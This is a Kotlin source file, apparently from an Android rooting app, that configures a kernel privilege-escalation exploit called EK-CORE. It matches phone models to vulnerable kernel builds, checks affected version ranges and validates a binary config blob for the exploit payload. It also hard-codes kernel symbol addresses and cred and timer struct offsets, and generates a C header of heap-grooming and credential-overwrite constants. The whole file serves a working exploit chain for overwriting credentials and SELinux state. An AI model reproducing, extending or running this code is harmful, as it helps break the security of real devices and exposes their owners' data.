        Known("AMP-AN10", "6.1.157-android14-11-g2646292297b1", "6.1.157-android14-11", "7cee5cf2d9b4", "AMP-AN10_6.1.157-android14-11", 27, 6, true),
        Known("APH-AN00", "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k", "6.12.58-android16-6", "2b158518f343", "APH-AN00_6.12.58-android16-6", 13, 4, true),
        Known("BVL-AN00", "6.1.157-android14-11-g7d3922fade43", "6.1.157-android14-11", "c0763623d248", "BVL-AN00_6.1.157-android14-11", 3, 0, true),
        Known("CGL-W60", "6.1.157-android14-11-gaaa383620ebf", "6.1.157-android14-11", "fd37e9004575", "CGL-W60_6.1.157-android14-11", 13, 45, true),
        Known("ELP-AN00", "6.1.128-android14-11-gec1055c9cbb5", "6.1.128-android14-11", "a928b82a79da", "ELP-AN00_6.1.128-android14-11", 19, 12, true),
        Known("MTN-AN00", "6.1.157-android14-11-g19a495a97bff", "6.1.157-android14-11", "d12938d9ccb5", "MTN-AN00_6.1.157-android14-11", 95, 87, true),
        Known("PTP-AN10", "6.6.118-android15-8-ga812a1946391-abogki576098434-4k", "6.6.118-android15-8", "195236370c8a", "PTP-AN10_6.6.118-android15-8", 4, 2, true),
        Known("PTP-AN10", "6.6.89-android15-8-g9f1d85cc0389-abogki440235034-4k", "6.6.89-android15-8", "96a9bc9e8c9b", "PTP-AN10_6.6.89-android15-8", 1, 0, true),
        Known("ROD2-W09", "6.1.157-android14-11-g8d63307071ad", "6.1.157-android14-11", "f5dbbced5a8d", "ROD2-W09_6.1.157-android14-11", 3, 0, true),
        // 来自另一份安装包里 30 个 per-build 目录（assets/EK-CORE-*/target.sh）。
        // 只做机型↔内核识别：这些 build 的常量烧进了各自的 exploit 二进制，
        // 我们没有对应的 boot.img，无法生成可跑的 device.cfg。
        Known("MLY-AN00", "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k", "6.12.58-android16-6", "", "EK-CORE", 0, 0, false),
        Known("BKQ-AN90", "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k", "6.12.58-android16-6", "", "EK-CORE", 0, 0, false),
        Known("BKQ-AN10", "6.12.23-android16-5-g45ea5e4bce8a-abogki445100407-4k", "6.12.23-android16-5", "", "EK-CORE-6123", 0, 0, false),
        Known("MLY-AN00", "6.12.23-android16-5-g45ea5e4bce8a-abogki445100407-4k", "6.12.23-android16-5", "", "EK-CORE-6123", 0, 0, false),
        Known("BSN-AN00", "6.12.58-android16-6-g459a4285ccf8-abogki532718632-4k", "6.12.58-android16-6", "", "EK-CORE-61258b", 0, 0, false),
        Known("MLY-AN00", "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k", "6.12.38-android16-5", "", "EK-CORE-6138", 0, 0, false),
        Known("BKQ-AN90", "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k", "6.12.38-android16-5", "", "EK-CORE-6138", 0, 0, false),
        Known("YLP-W00", "6.12.38-android16-5-g7ae8ec909e03-abogki471017112-4k", "6.12.38-android16-5", "", "EK-CORE-6138y", 0, 0, false),
        Known("BKQ-AN10", "6.12.38-android16-5-g7ae8ec909e03-abogki471017112-4k", "6.12.38-android16-5", "", "EK-CORE-6138y", 0, 0, false),
        Known("WKL-AN20", "6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k", "6.18.21-android17-5", "", "EK-CORE-61821", 0, 0, false),
        Known("WKL-AN80", "6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k", "6.18.21-android17-5", "", "EK-CORE-61821", 0, 0, false),
        Known("BRM-AN00", "6.18.21-android17-5-ge186062ea75f-abogki564062290-4k", "6.18.21-android17-5", "", "EK-CORE-61821-brm", 0, 0, false),
        Known("MLY-AN00", "6.12.23-android16-5-gcd85666d7884-abogki452537391-4k", "6.12.23-android16-5", "", "EK-CORE-g856", 0, 0, false),
        Known("APT-AN00", "6.6.58-android15-8-g6484937db664-abogki407459068-4k", "6.6.58-android15-8", "", "EK-CORE-6658", 0, 0, false),
        Known("MTN-AN00", "6.1.128-android14-11-g2e1f0741dafb", "6.1.128-android14-11", "", "EK-CORE-g2e1f", 0, 0, false),
        Known("MTN-AN00", "6.1.128-android14-11-g8a4968670f1c", "6.1.128-android14-11", "", "EK-CORE-g8a496", 0, 0, false),
        Known("VKJ-AN90", "6.6.118-android15-8-g554929766a0d-abogki544555896-4k", "6.6.118-android15-8", "ebb5bd6e70c9", "VKJ-AN90_6.6.118-android15-8", 15, 17, true),
    )

    /** 已收录、但这台机器只能用标定补全的内核。 */
    fun knownFor(release: String?, @Suppress("UNUSED_PARAMETER") model: String? = null): Known? {
        if (release.isNullOrBlank()) return null
        // 先按内核 key 认：同一颗内核不管装在哪个型号上都算「已收录」
        val key = kernelKey(release)
        val exact = KNOWN.filter { kernelKey(it.release) == key }
        val hits = if (exact.isNotEmpty()) exact else KNOWN.filter { release.startsWith(it.release) }
        return hits.firstOrNull()
    }



/** 当前内核能直接对上哪个内置 profile。 */
    fun profileFor(release: String?, @Suppress("UNUSED_PARAMETER") model: String? = null): Profile? {
        if (release.isNullOrBlank()) return null
        // 只认内核：版本号 + g<hash>。同一颗内核装在哪个型号上都算命中，
        // 机型标记（models）不再参与判定——否则「同内核不同机型」会被误挡。
        val key = kernelKey(release)
        val exact = PROFILES.filter { kernelKey(it.release) == key }
        val hits = if (exact.isNotEmpty()) exact else PROFILES.filter { RelMatch.same(release, it.prefix) || RelMatch.same(release, it.release) }
        return hits.firstOrNull()
    }

    /**
     * 下发给 payload 的 cfg 字节。
     * 优先用本机标定过的（且内核版本对得上），否则用内置 profile，都没有就返回 null。
     */
    /**
     * 两个内核版本串是不是同一颗内核。
     * ROM 之间细节会飘（后缀 -4k、abogki 段、是否被截断），所以按「去掉尾部 -Nk 后
     * 前 22 个字符一致」判定，两个方向都试，避免 标定 写进去、运行时又认不出来。
     */
    /**
     * EK-CORE 的受影响区间（上游披露）：
     *   5.7 <= k < 6.6.158；6.12.* < 6.12.112；6.18.* < 6.18.54；7.2.* < 7.2.8；7.3-rc4 之前。
     * 区间外（5.4、6.6.158+、6.12.112+、6.18.54+、7.2.8+ 等）没有这个 bug，
     * 既不该出现在内置表里，也不该让用户去跑一遍注定失败的链。
     */
    fun isVulnerable(release: String?): Boolean {
        val v = parseVersion(release) ?: return true      // 认不出就不拦，交给后续匹配
        val (major, minor, patch) = v
        return when {
            major < 5 -> false
            major == 5 && minor < 7 -> false
            major < 6 -> true                              // 5.7 .. 5.x
            major == 6 && minor < 6 -> true                // 6.0 .. 6.5
            major == 6 && minor == 6 -> patch < 158
            major == 6 && minor == 12 -> patch < 112
            major == 6 && minor == 18 -> patch < 54
            major == 7 && minor == 2 -> patch < 8
            // 7.3 只有 -rc4 之前受影响；正式版（无 -rcN）先不认
            major == 7 && minor == 3 -> Regex("-rc(\\d+)", RegexOption.IGNORE_CASE).find(release.orEmpty())
                ?.groupValues?.get(1)?.toIntOrNull()?.let { it in 1..3 } ?: false
            else -> false
        }
    }

    private fun parseVersion(release: String?): Triple<Int, Int, Int>? {
        if (release.isNullOrBlank()) return null
        val m = Regex("^(\\d+)\\.(\\d+)(?:\\.(\\d+))?").find(release.trim()) ?: return null
        val a = m.groupValues[1].toIntOrNull() ?: return null
        val b = m.groupValues[2].toIntOrNull() ?: return null
        val c = m.groupValues[3].toIntOrNull() ?: 0
        return Triple(a, b, c)
    }

    fun sameKernel(a: String, b: String): Boolean {
        val ka = kernelKey(a)
        val kb = kernelKey(b)
        // 两边都能取出「版本号 + g<hash>」时，必须 hash 一致才算同一颗内核。
        // 以前退化成「前 22 个字符相同」，而 6.1.157 家族的公共前缀本身就超过 22 个字符，
        // 结果 BVL-AN16 的 g7db56fb8f741 被当成 ELP 的 g7d3922fade43 —— 界面显示「已适配」，
        // 实际没有 cfg，一点就 NO_CFG。
        val hashed = { k: String -> k.contains("-g") && k.length > k.indexOf("-g") + 2 }
        if (ka.isNotEmpty() && kb.isNotEmpty() && hashed(ka) && hashed(kb))
            return ka == kb
        if (ka.isNotEmpty() && kb.isNotEmpty() && ka == kb) return true
        fun norm(s: String) = s.trim().lowercase().replace(Regex("-\\d+k$"), "")
        val x = norm(a)
        val y = norm(b)
        if (x.isEmpty() || y.isEmpty()) return false
        return x == y
    }

    /**
     * 内核身份 key：主版本号 + g 后面的 build 哈希前 12 位。
     *
     * `6.6.118-android15-8-g554929766a0d-abogki544555896-4k` → `6.6.118-g554929766a0d`
     *
     * 「这台上能不能跑」只看这个 key —— 同一颗内核换个机型名也照样能跑；
     * 机型只在同一 key 有多条记录时当 tiebreak。
     */
    fun kernelKey(release: String?): String {
        val s = release?.trim()?.lowercase().orEmpty()
        if (s.isEmpty()) return ""
        val ver = Regex("^\\d+\\.\\d+\\.\\d+").find(s)?.value ?: s.take(8)
        val hash = Regex("g([0-9a-f]{8,40})").find(s)?.groupValues?.get(1)?.take(12)
        return if (hash.isNullOrEmpty()) ver else "$ver-g$hash"
    }

    /**
     * 显示用的 release：去掉 git describe 的提交计数段。
     *
     * `5.10.218-android12-9-00060-g821a11a160ed-ab12930949` → `5.10.218-android12-9-g821a11a160ed-ab12930949`
     *
     * 只用于界面，**匹配一律用原始 release** —— 真机 uname -r 里是带这串数字的，
     * 删掉之后 startsWith 就对不上了。
     */
    fun prettyRelease(release: String?): String =
        release.orEmpty().replace(Regex("-(\\d{5})(?=-g)"), "")

    /** 给日志看的一行：cur / stored / cfg 文件 / 结论。 */
    fun cfgDiagnosis(ctx: android.content.Context): String {
        val cur = System.getProperty("os.version").orEmpty()
        val stored = ctx.getSharedPreferences("cfg", android.content.Context.MODE_PRIVATE)
            .getString("release", null)
        val file = cfgFile(ctx)
        val has = file.isFile
        val verdict = when {
            !has -> "无 cfg 文件"
            stored == null -> "有 cfg 但没记录来源内核"
            sameKernel(cur, stored) -> "命中"
            else -> "版本不一致（已忽略）"
        }
        return "cur=${cur.ifEmpty { "?" }} stored=${stored ?: "?"} file=$has n=${PROFILES.size} v=${BuildConfig.VERSION_NAME} → $verdict"
    }

    fun cfgBytesForCurrentKernel(ctx: android.content.Context): ByteArray? {
        val cur = System.getProperty("os.version").orEmpty()
        val stored = ctx.getSharedPreferences("cfg", android.content.Context.MODE_PRIVATE)
            .getString("release", null)
        val file = cfgFile(ctx)
        if (file.isFile && stored != null && sameKernel(cur, stored)) {
            val raw = runCatching { file.readBytes() }.getOrNull()
            if (raw != null && cfgBlobValid(raw)) return raw
        }
        // 内置/导入候选逐个试：排在前面的 profile 拼不出合法 cfg 时，不应让后面的同内核候选陪葬。
        val candidates = listOfNotNull(profileFor(cur), ProfileStore.match(ctx, cur))
        return candidates.firstNotNullOfOrNull { p ->
            runCatching { emitCfgBlob(p.symbols, p.offsets, p.measured, p.schedAnchors) }.getOrNull()
                ?.takeIf { cfgBlobValid(it) }
        }
    }

    /** Strict wire validation used before reusing a cached device.cfg. */
    fun cfgBlobValid(bytes: ByteArray): Boolean {
        // 与 payload/src/runtime_cfg.h 的 load_device_cfg() 逐条对齐：这里放行的 blob，
        // C 端必须同样收下；否则 6.6 会静默跑编译期默认值、6.12 直接无布局可用。
        if (bytes.size < 12 + 38 * 8 + 5 * 4 || bytes.size > 1024) return false
        if (String(bytes, 0, 8, Charsets.US_ASCII) != "EXKCFG01") return false
        val b = java.nio.ByteBuffer.wrap(bytes).order(java.nio.ByteOrder.LITTLE_ENDIAN)
        val count = b.getInt(8)
        if (count != 38 && count != 39) return false
        if (b.remaining() < count * 8 + 20 + 4) return false   // 字段 + 5 个事件 id + anchors 计数
        val v2 = count == 39
        val f = LongArray(count)
        b.position(12)   // 跳过 8 字节 magic + u32 count，再顺序读字段
        for (i in 0 until count) f[i] = b.getLong()
        // v2 在第 29 个字段后多一个重复的 cred_uid，逻辑字段号 i>=29 要整体后移一格。
        fun field(i: Int): Long = f[if (v2 && i >= 29) i + 1 else i]
        val itimerSize = field(16)
        val itimerNode = field(17)
        val timerObj = field(22)
        val credUidOff = field(23)
        val credSecurity = field(24)
        val selinuxBlobOff = field(30)
        // 5 个 u32 事件 id：C 端不校验取值，这里同样不校验。
        b.position(12 + count * 8 + 20)
        if (b.remaining() < 4) return false
        val anchors = b.getInt()
        if (anchors !in 0..8) return false
        if (b.remaining() < anchors * 8) return false
        b.position(b.position() + anchors * 8)
        if (b.remaining() != 16 + 18 * 8) return false
        if (String(bytes, b.position(), 8, Charsets.US_ASCII) != "EXKEXT01") return false
        b.position(b.position() + 8)
        if (b.getInt() != 18 || b.getInt() != 0) return false
        val e = LongArray(18) { b.getLong() }
        val capInheritable = e[0]
        val capEffective = e[1]
        val stride = e[2]
        val rbR = e[3]
        val rbL = e[4]
        val osid = e[5]
        val sid = e[6]
        val bias = e[7]               // int64，有符号比较
        val kmemSite = e[8]
        val kmemPtr = e[9]
        val kmemReq = e[10]
        val kmemAlloc = e[11]
        val pagePfn = e[12]
        val pageOrder = e[13]
        val pageGfp = e[14]
        val pageMigra = e[15]
        val perSlab = e[16]
        val recordMin = e[17]
        // C 端这些字段都是 uint64：用无符号比较，负的 Long 等同超大值，会被拒。
        fun uGt(x: Long, y: Long) = java.lang.Long.compareUnsigned(x, y) > 0
        fun uGe(x: Long, y: Long) = java.lang.Long.compareUnsigned(x, y) >= 0
        if (timerObj == 0L || uGt(timerObj, 1L shl 20)) return false
        if (itimerSize == 0L || uGt(itimerSize, timerObj)) return false
        if (uGe(itimerNode, timerObj) || (itimerNode and 7L) != 0L) return false
        if (stride != 8L) return false
        if (uGe(credUidOff, credSecurity)) return false
        if (uGt(capInheritable + 5 * stride, credSecurity)) return false
        if (uGt(capEffective + 5 * stride, credSecurity)) return false
        if (uGe(rbR, 64L) || uGe(rbL, 64L) || (rbR and 7L) != 0L || (rbL and 7L) != 0L) return false
        if (uGt(itimerNode + rbR + 8, timerObj)) return false
        if (uGt(itimerNode + rbL + 8, timerObj)) return false
        if (perSlab == 0L || (perSlab and (perSlab - 1)) != 0L) return false
        if (uGt(selinuxBlobOff, 4096L) || uGt(osid, 64L) || uGt(sid, 64L)) return false
        if (bias < -128L || bias > 128L) return false
        if (uGt(kmemSite, 128L) || uGt(kmemPtr, 128L) || uGt(kmemReq, 128L) || uGt(kmemAlloc, 128L)) return false
        if (uGt(pagePfn, 128L) || uGt(pageOrder, 128L) || uGt(pageGfp, 128L) || uGt(pageMigra, 128L)) return false
        if (uGt(24L, recordMin) || uGt(recordMin, 128L)) return false
        if (uGt(pagePfn + 8, pageGfp) || uGt(pageOrder + 4, pageGfp)) return false
        if (uGt(pageGfp + 8, 128L) || uGt(pageMigra + 4, 128L)) return false
        return true
    }

    /**
     * 内置基线（= payload 编译期常量，内核 6.6.118-android15-8-g554929766a0d）。
     * 没选 boot.img 时用它生成 device.cfg，等价于"把当前常量重新下发一遍"。
     */
    object Baseline {
        val symbols: Map<String, Long> = mapOf(
            "do_timer_create" to 0xFFFFFFC0803AFC58uL.toLong(),
            "selinux_state" to 0xFFFFFFC0823BA418uL.toLong(),
            "panic_on_warn" to 0xFFFFFFC08216AE0CuL.toLong(),
            "root_user" to 0xFFFFFFC08218F228uL.toLong(),
            "init_user_ns" to 0xFFFFFFC08218EF98uL.toLong(),
            "init_ucounts" to 0xFFFFFFC082190CF8uL.toLong(),
            "init_groups" to 0xFFFFFFC082190788uL.toLong(),
        )

        val offsets = Offsets(
            itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
            itimerFiring = 0xB8, itimerHandling = 0xC0,
            taskCred = 0x820, taskComm = 0x830,
            credSize = 0xB8, credUid = 0x8,
            credSecurity = 0x80, credUser = 0x88, credUserNs = 0x90,
            credUcounts = 0x98, credGroups = 0xA0,
        )
        const val release = "6.6.118-android15-8-g554929766a0d-abogki544555896-4k"
    }

    /** device.cfg 放哪（App 私有目录），部署时会被推到设备上同名路径。 */
    fun cfgFile(ctx: android.content.Context): java.io.File =
        java.io.File(ctx.filesDir, "device.cfg")

    private fun h(v: Long) = "0x" + java.lang.Long.toHexString(v)
    private fun h(v: Int) = "0x" + Integer.toHexString(v)

    /**
     * 生成与 tools/gen-config.py 同构的 device_config.h。
     * 9.688（m11708）：98260 下架后它只作历史导出 —— 随包已经没有消费这份头文件的 C 源，
     * `tools/build-payload.sh` 现在编的是 ek143204 的 uar（不吃 device_config.h）。
     */
    fun emitHeader(
        kernelRelease: String,
        syms: Map<String, Long>,
        off: Offsets,
        m: Measured,
        btfSha256: String,
        kallsymsSha256: String,
    ): String {
        val missing = CORE_SYMBOLS.filter { (syms[it] ?: 0L) == 0L }
        require(missing.isEmpty()) { "kallsyms 缺少符号：${missing.joinToString()}" }

        val timerSite = syms["do_timer_create"]!! + m.timerSiteOffset.toLong()
        val low21 = timerSite and 0x1FFFFF
        val ts = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.ROOT).format(Date())

        // 先取出来：Kotlin 的模板表达式里不能写 \"key\" 这种转义引号
        val symSelinux = syms["selinux_state"]!!
        val symPanic = syms["panic_on_warn"] ?: 0L
        val symRootUser = syms["root_user"]!!
        val symUserNs = syms["init_user_ns"]!!
        val symUcounts = syms["init_ucounts"]!!
        val symGroups = syms["init_groups"]!!

        return buildString {
            appendLine("/*")
            appendLine(" * device_config.h - 机型相关常量（ExtractKit 标定页生成，不要手改）")
            appendLine(" *")
            appendLine(" * kernel_release : $kernelRelease")
            appendLine(" * generated_at   : $ts")
            appendLine(" * btf      sha256: $btfSha256")
            appendLine(" * kallsyms sha256: $kallsymsSha256")
            appendLine(" */")
            appendLine("#ifndef DEVICE_CONFIG_H")
            appendLine("#define DEVICE_CONFIG_H")
            appendLine()
            appendLine("/* ---- kmem tracepoint event id（每个 build 都变，必须实测） ---- */")
            appendLine("#define EV_CACHE_ALLOC ${m.evCacheAlloc}")
            appendLine("#define EV_CACHE_FREE ${m.evCacheFree}")
            appendLine("#define EV_PAGE_FREE ${m.evPageFree}")
            appendLine("#define EV_PAGE_ALLOC ${m.evPageAlloc}")
            appendLine("#define EV_PCPU_DRAIN ${m.evPcpuDrain}")
            appendLine()
            appendLine("/* ---- kmem 记录字段偏移（稳定） ---- */")
            appendLine("#define OFF_SITE 8")
            appendLine("#define OFF_PTR 16")
            appendLine("#define OFF_REQ 24")
            appendLine("#define OFF_ALLOC 32")
            appendLine("#define OFF_PFN 8")
            appendLine("#define OFF_ORDER 16")
            appendLine()
            appendLine("/* ---- struct k_itimer（BTF） ---- */")
            appendLine("#define ITIMER_SIZE ${h(off.itimerSize)}")
            appendLine("#define ITIMER_NODE ${h(off.itimerNode)}")
            appendLine("#define ITIMER_HEAD ${h(off.itimerHead)}")
            appendLine("#define ITIMER_ELIST ${h(off.itimerElist)}")
            appendLine("#define ITIMER_FIRING ${h(off.itimerFiring)}")
            appendLine("#define ITIMER_HANDLING ${h(off.itimerHandling)}")
            appendLine("#define TIMER_OBJ ${h(off.itimerSize)}")
            appendLine()
            appendLine("/* ---- posix_timers_cache 整形（SLUB 行为，需实测） ---- */")
            appendLine("#define PADDING_TIMERS (${m.paddingSlabs} * ${m.objectsPerSlab})")
            appendLine("#define NTIMERS ${m.ntimers}")
            appendLine("#define VICTIM_IDX ${m.victimIdx}")
            appendLine("#define LOCKERS ${m.lockers}")
            appendLine("#define VMA_COUNT ${m.vmaCount}UL")
            appendLine("#define HELPER_STACK (1UL << 20)")
            appendLine()
            appendLine("/* ---- cred_jar（实测） ---- */")
            appendLine("#define CRED_REQ ${h(m.credReq)}")
            appendLine("#define CRED_ALLOC ${h(m.credAlloc)}")
            appendLine("#define CRED_SITE_LOW21 ${h(m.credSiteLow21)}UL")
            appendLine()
            appendLine("/* ---- 链接期地址（kallsyms）与 slide 基准 ---- */")
            appendLine("#define STATIC_TIMER_SITE ${h(timerSite)}ULL	/* do_timer_create+${h(m.timerSiteOffset)} */")
            appendLine("#define TIMER_SITE_LOW21 ${h(low21)}UL")
            appendLine()
            appendLine("#define SELINUX_STATE_STATIC ${h(symSelinux)}ULL")
            appendLine("#define PANIC_ON_WARN_STATIC ${h(symPanic)}ULL")
            appendLine("#define ROOT_USER_STATIC ${h(symRootUser)}ULL")
            appendLine("#define INIT_USER_NS_STATIC ${h(symUserNs)}ULL")
            appendLine("#define INIT_UCOUNTS_STATIC ${h(symUcounts)}ULL")
            appendLine("#define INIT_GROUPS_STATIC ${h(symGroups)}ULL")
            appendLine()
            appendLine("/* ---- task_struct（BTF + 实测） ---- */")
            appendLine("#define OFF_TASK_CRED ${h(off.taskCred)}ULL")
            appendLine("#define OFF_TASK_COMM ${h(off.taskComm)}ULL")
            appendLine("#define TASK_ALLOC_LOW21 ${h(m.taskAllocLow21)}UL")
            appendLine("#define TASK_ALLOC_BYTES ${h(m.taskAllocBytes)}ULL")
            appendLine("#define TASK_ALLOC_ROUND ${h(m.taskAllocBytes)}ULL")
            appendLine()
            appendLine("/* ---- struct cred（BTF） ---- */")
            appendLine("#define CRED_UID_OFF ${h(off.credUid)}ULL")
            appendLine("#define CRED_OFF_SECURITY ${h(off.credSecurity)}ULL")
            appendLine("#define CRED_OFF_USER ${h(off.credUser)}ULL")
            appendLine("#define CRED_OFF_USER_NS ${h(off.credUserNs)}ULL")
            appendLine("#define CRED_OFF_UCOUNTS ${h(off.credUcounts)}ULL")
            appendLine("#define CRED_OFF_GROUPS ${h(off.credGroups)}ULL")
            appendLine("#define CRED_BLOB_OFF ${h(m.credBlobOff)}UL")
            appendLine("#define SELINUX_BLOB_OFF ${h(m.selinuxBlobOff)}ULL")
            appendLine("#define SELINUX_SID_KERNEL ${m.selinuxSidKernel}U")
            appendLine("#define FULLCAP 0x1ffffffffffULL")
            appendLine()
            appendLine("#endif /* DEVICE_CONFIG_H */")
        }
    }
}
